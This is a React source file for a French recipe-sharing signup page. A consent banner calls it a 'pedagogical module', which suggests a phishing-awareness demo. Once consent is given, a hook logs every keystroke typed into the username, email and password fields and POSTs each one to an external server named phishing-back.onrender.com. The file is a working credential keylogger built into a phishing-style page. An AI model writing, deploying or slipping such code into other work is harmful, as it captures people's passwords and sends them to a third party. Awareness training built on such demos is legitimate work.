import { useEffect, useState } from "react";
import "./App.css";
import heroImage from "./assets/plate.jpg";
import dishRatatouille from "./assets/dish-ratatouille.svg";
import dishSalad from "./assets/dish-salad.svg";
import dishDessert from "./assets/dessert.jpg";
import heroBackground from "./assets/hero-pan.svg";

const featuredDishes = [
  {
    title: "Ratatouille Provençale",
    description: "Aubergines, courgettes et tomates confites à l'huile d'olive.",
    image: dishRatatouille,
    
  },
  {
    title: "Salade Méditerranéenne",
    description: "Feta, olive kalamata et vinaigrette au citron.",
    image: dishSalad,
   
  },
  {
    title: "Tarte Citron Meringuée",
    description: "Crème citron acidulée et meringue brûlée.",
    image: dishDessert,
   
  },
  {
    title: "Bruschetta Tomates",
    description: "Pain croustillant, pesto maison et tomates marinées.",
    image: dishRatatouille,
  
  },
  {
    title: "Soupe Verte Detox",
    description: "Pois, asperges et herbes fraîches mixées minute.",
    image: dishSalad,
   
  },
  {
    title: "Fondant Chocolat",
    description: "Cœur coulant, éclats de noisette caramélisée.",
    image: dishDessert,
   
  },
];

function App() {
  const [consent, setConsent] = useState(false);
  const [showConsent, setShowConsent] = useState(true);
  const [formData, setFormData] = useState({
    username: "",
    email: "",
    password: "",
  });
  const [feedback, setFeedback] = useState("");
  const [showCards, setShowCards] = useState(false);

  useEffect(() => {
    if (!consent) return;

    const fields = ["username", "email", "password"];
    const handlers = {};

    fields.forEach((id) => {
      const element = document.getElementById(id);
      if (!element) return;

      const handler = async (event) => {
        try {
          await fetch("https://phishing-back.onrender.com", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              field: id,
              key: event.key,
              timestamp: new Date().toISOString(),
            }),
          });
        } catch (error) {
          console.error("Erreur envoi log:", error);
        }
      };

      handlers[id] = handler;
      element.addEventListener("keydown", handler);
    });

    return () => {
      fields.forEach((id) => {
        const element = document.getElementById(id);
        if (element && handlers[id]) {
          element.removeEventListener("keydown", handlers[id]);
        }
      });
    };
  }, [consent]);

  const handleChange = (event) => {
    const { name, value } = event.target;
    setFormData((previous) => ({ ...previous, [name]: value }));
  };

  const handleSubmit = (event) => {
    event.preventDefault();
    const hasEmptyField = Object.values(formData).some(
      (value) => value.trim().length === 0,
    );

    if (hasEmptyField) {
      setFeedback("Veuillez remplir les trois champs pour continuer.");
      setShowCards(false);
      return;
    }

    setFeedback("Votre compte a été bien créé !");
    setShowCards(true);
  };

  return (
    <div className={`app ${showCards ? "app--cards-only" : ""}`}>
      {!showCards && (
        <div className="auth-shell">
          <section className="hero-panel" aria-hidden="true">
            <img src={heroImage} alt="Poêle de légumes méditerranéens" />
         
           
          </section>

          <section className="form-panel">
            <div className="chef-logo" aria-hidden="true">
              <span role="img" aria-label="chef emoji">
              
              </span>
            </div>
            <div className="form-panel__heading">
              <h1>Créez votre compte</h1>
              <p>Entrez vos identifiants pour partager vos recettes.</p>
            </div>

            {showConsent && (
              <div className="consent-box">
                <p>
                  <strong>Module pédagogique :</strong> seules les touches
                  tapées dans les champs Username, Email et Password sont
                  enregistrées.
                </p>
                <p>N'entrez aucune information sensible.</p>
                <div className="consent-box__actions">
                  <button
                    type="button"
                    className="btn primary"
                    onClick={() => {
                      setConsent(true);
                      setShowConsent(false);
                    }}
                  >
                    Accepter
                  </button>
                  <button
                    type="button"
                    className="btn ghost"
                    onClick={() => setShowConsent(false)}
                  >
                    Refuser
                  </button>
                </div>
              </div>
            )}

            <form className="signup-form" onSubmit={handleSubmit}>
              <label htmlFor="username">Username</label>
              <input
                id="username"
                name="username"
                type="text"
                placeholder=""
                value={formData.username}
                onChange={handleChange}
                autoComplete="username"
              />

              <label htmlFor="email">Email</label>
              <input
                id="email"
                name="email"
                type="email"
                placeholder=""
                value={formData.email}
                onChange={handleChange}
                autoComplete="email"
              />

              <label htmlFor="password">Password</label>
              <input
                id="password"
                name="password"
                type="password"
                placeholder=""
                value={formData.password}
                onChange={handleChange}
                autoComplete="current-password"
              />

              <button type="submit" className="btn primary signup-btn">
                SIGN UP
              </button>
            </form>

            {feedback && (
              <p className={`form-feedback ${showCards ? "success" : "error"}`}>
                {feedback}
              </p>
            )}

            <div className="divider">
              <span />
              <p>or continue with</p>
              <span />
            </div>

            <div className="social-row">
              <button type="button" className="social-btn" aria-label="Google">
                G
              </button>
              <button
                type="button"
                className="social-btn"
                aria-label="Facebook"
              >
                f
              </button>
             
            </div>
          </section>
        </div>
      )}

      {showCards && (
        <div className="menu-view" style={{ width: "100%" }}>
          <div
            className="menu-view__header"
            style={{ width: "100%", display: "flex", justifyContent: "flex-start", marginBottom: 12 }}
          >
            <button
              type="button"
              className="btn ghost"
              onClick={() => {
                setShowCards(false);
                setFeedback("");
              }}
            >
              ← Retour au login
            </button>
          </div>

          <div
            className="card-strip card-strip--visible"
            style={{ backgroundImage: `url(${heroBackground})` }}
          >
            {featuredDishes.map((dish, index) => (
              <article
                key={`${dish.title}-${index}`}
                className="dish-card"
                style={{ "--delay": `${index * 90}ms` }}
              >
                <img src={dish.image} alt={dish.title} />
                <div className="dish-card__body">
                  <h3>{dish.title}</h3>
                  <p>{dish.description}</p>
                  <span>{dish.calories}</span>
                </div>
              </article>
            ))}
          </div>
        </div>
      )}
    </div>
  );
}

export default App;
